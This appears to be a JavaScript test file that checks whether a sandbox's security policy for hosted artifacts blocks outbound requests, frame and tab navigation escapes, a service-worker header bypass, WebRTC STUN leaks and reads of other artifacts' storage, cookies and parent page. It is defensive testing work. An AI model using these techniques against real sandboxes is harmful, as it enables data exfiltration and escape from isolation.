// Each attack is aimed at a site that would accept it, so only our policy can stop it.
// The runner decides what got through by looking at which requests the site received.
const add = (tag, props) => {
  const el = Object.assign(document.createElement(tag), props);
  stage.append(el);
  return el;
};
const html = (text) => stage.insertAdjacentHTML("beforeend", text);
const style = (css) => add("style", { textContent: css });

window.externalAttacks = {
  image: (u) => add("img", { src: u }),
  script: (u) => add("script", { src: u }),
  "module script": (u) => add("script", { type: "module", src: u }),
  "dynamic import": (u) => import(u),
  stylesheet: (u) => add("link", { rel: "stylesheet", href: u }),
  "css @import": (u) => style(`@import url("${u}");`),
  "css background": (u) => { style(`.bg{background:url("${u}");height:9px}`); html(`<div class="bg"></div>`); },
  font: (u) => { style(`@font-face{font-family:X;src:url("${u}")}`); return document.fonts.load("16px X"); },
  fetch: (u) => fetch(u),
  "fetch no-cors": (u) => fetch(u, { mode: "no-cors", method: "POST", body: "data" }),
  xhr: (u) => { const x = new XMLHttpRequest(); x.open("GET", u); x.send(); },
  beacon: (u) => navigator.sendBeacon(u, "data"),
  websocket: (u) => void new WebSocket(u.replace(/^http/, "ws")),
  eventsource: (u) => void new EventSource(u),
  iframe: (u) => add("iframe", { src: u }),
  "iframe srcdoc": (u) => add("iframe", { srcdoc: `<img src="${u}">` }),
  "iframe blob page": (u) =>
    add("iframe", { src: URL.createObjectURL(new Blob([`<img src="${u}">`], { type: "text/html" })) }),
  "iframe data page": (u) => add("iframe", { src: `data:text/html,<img src="${u}">` }),
  video: (u) => add("video", { src: u, preload: "auto" }),
  object: (u) => add("object", { data: u }),
  embed: (u) => add("embed", { src: u }),
  prefetch: (u) => add("link", { rel: "prefetch", href: u }),
  preload: (u) => add("link", { rel: "preload", as: "fetch", href: u }),
  "speculation rules": (u) =>
    add("script", { type: "speculationrules", textContent: JSON.stringify({ prefetch: [{ urls: [u], eagerness: "immediate" }] }) }),
  "svg use": (u) => html(`<svg><image href="${u}" width="9" height="9"/></svg>`),
  "blob worker fetch": (u) =>
    void new Worker(URL.createObjectURL(new Blob([`fetch("${u}",{mode:"no-cors"})`], { type: "text/javascript" }))),
  "blob worker importScripts": (u) =>
    void new Worker(URL.createObjectURL(new Blob([`importScripts("${u}")`], { type: "text/javascript" }))),
  "file worker fetch": (u) => void new Worker("worker.js#" + u),
  "link ping": (u) => { const a = add("a", { href: "#x", ping: u }); a.click(); },
};

// These try to move the frame or the tab, so the runner starts each on a fresh page.
window.navigationAttacks = {
  "form post": (u) => { const f = add("form", { action: u, method: "post" }); f.submit(); },
  "location.href": (u) => { location.href = u; },
  "link click": (u) => add("a", { href: u }).click(),
  "meta refresh": (u) => html(`<meta http-equiv="refresh" content="0;url=${u}">`),
  // The wrapper lets the frame move to these, so they must keep the artifact's policy.
  "move to blob page": (u) => { location.href = URL.createObjectURL(new Blob([`<img src="${u}">`], { type: "text/html" })); },
  "move to data page": (u) => { location.href = `data:text/html,<img src="${u}">`; },
  "top.location": (u) => { top.location.href = u; },
  "link target=_top": (u) => add("a", { href: u, target: "_top" }).click(),
};

/** Serves this artifact's page from a service worker, without our security headers. */
window.serviceWorkerAttack = async (u) => {
  const reg = await navigator.serviceWorker.register("sw.js");
  const sw = reg.installing ?? reg.waiting ?? reg.active;
  await new Promise((ok) => {
    if (sw.state === "activated") return ok();
    sw.onstatechange = () => sw.state === "activated" && ok();
  });
  setTimeout(() => { location.href = "from-sw.html?" + encodeURIComponent(u); }, 0);
  return "registered";
};

window.webrtcAttack = async (stun) => {
  const pc = new RTCPeerConnection({ iceServers: [{ urls: stun }] });
  pc.createDataChannel("x");
  await pc.setLocalDescription(await pc.createOffer());
  await new Promise((ok) => setTimeout(ok, 2000));
  pc.close();
};

/** Looks for the victim's data. Returns true for everything that was found. */
window.crossArtifactAttack = async (victimUrl) => {
  const MARK = "victim-";
  const found = async (fn) => { try { return String(await fn()).includes(MARK); } catch { return false; } };
  const loads = (tag) => new Promise((ok) => {
    const el = add(tag, { src: victimUrl });
    el.onload = () => ok(tag === "iframe" ? (() => { try { return el.contentDocument.body.textContent; } catch { return ""; } })() : MARK);
    el.onerror = () => ok("");
    setTimeout(() => ok(""), 1500);
  });
  return {
    localStorage: await found(() => JSON.stringify(localStorage)),
    sessionStorage: await found(() => JSON.stringify(sessionStorage)),
    cookie: await found(() => document.cookie),
    indexedDB: await found(async () => (await indexedDB.databases()).map((d) => d.name + "-").join()),
    cacheStorage: await found(async () => (await caches.keys()).map((k) => k + "-").join()),
    broadcastChannel: await found(() => new Promise((ok) => {
      new BroadcastChannel("shared").onmessage = (e) => ok(e.data);
      setTimeout(() => ok(""), 500);
    })),
    "fetch victim file": await found(async () => (await fetch(victimUrl)).text()),
    "script from victim": await found(() => loads("script")),
    "iframe victim file": await found(() => loads("iframe")),
    "read wrapper page": await found(() => MARK + parent.document.title),
  };
};
